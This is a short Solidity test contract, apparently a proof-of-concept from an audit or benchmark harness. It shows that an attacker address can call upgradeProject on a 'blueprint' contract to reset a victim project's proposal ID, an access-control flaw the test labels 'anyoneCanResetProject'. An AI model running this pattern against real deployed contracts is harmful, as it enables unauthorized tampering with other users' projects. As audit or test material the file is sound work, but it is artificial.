// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_90_L02_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);

    function _submitSignedProposal(bytes32 pid) internal returns (bytes32 requestID, address signer) {
        string memory rec = "base64RecParam";
        string memory url = "https://app.crestal.network";
        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        uint256 pk = 0xA11CE;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        signer = vm.addr(pk);
        requestID = blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, abi.encodePacked(r, s, v));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);

        bytes32 pid = keccak256("victim-project-l02");
        (bytes32 requestID, address signer) = _submitSignedProposal(pid);
        require(requestID != bytes32(0), "proposal not created");

        (, bytes32 beforeProposalID,) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposalID != bytes32(0), "setup: proposal id not set");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("anyoneCanResetProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposalID,) = blueprint.getProjectInfo(pid);
        assertEq(afterProposalID, bytes32(0), "project proposal id was not reset");
    }
}
